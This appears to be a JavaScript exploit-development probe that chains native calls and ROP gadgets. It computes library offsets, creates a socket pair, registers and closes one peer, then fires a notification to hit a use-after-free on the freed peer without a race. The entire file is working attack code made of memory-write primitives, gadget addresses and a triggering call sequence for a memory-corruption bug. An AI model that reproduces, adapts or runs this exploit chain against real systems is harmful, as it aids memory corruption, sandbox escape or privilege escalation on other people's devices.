// probe245 — deterministic peer UAF, NO reclaim.
// Same as probe100 (link24 -> register A -> close B -> notify) but with the
// spray sockets removed, so the notifier follows A+0x448 into a *freed* peer.
// If this crashes, the bug needs no race at all.
const IFX = 1;
function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const SOCKPAIR = b + 0x1cb00;
  const NLC = b + 0x1d570;
  const CLOSE = b + 0x1c500;
  const MOV_EDI = native_context.module + 0x25b5a51;

  const pair = m(16);
  write32(pair + 8, 0xffffffff);
  const dummy = m(4);

  const calls = [];
  calls.push({ address: SOCKPAIR, args: [1, 1, 0, pair], tag: 'sp' });
  calls.push({ address: NLC, args: [-1, 0x20000024, pair, 12], tag: 'link24' });
  calls.push({ address: NLC, args: [IFX, 0x20000003, pair + 4, 8], tag: 'regA' });
  calls.push({ raw: [t.pop_rdi, pair, MOV_EDI, CLOSE], tag: 'closeB' });
  calls.push({ address: NLC, args: [IFX, 0x20000010, dummy, 4], tag: 'ntf' });
  calls.push({ address: NLC, args: [IFX, 0x20000007, pair + 4, 8], tag: 'relA' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  globalThis.PROBE_OUTPUTS = [{ tag: 'pair', addr: pair, length: 16 }];
  return calls;
}
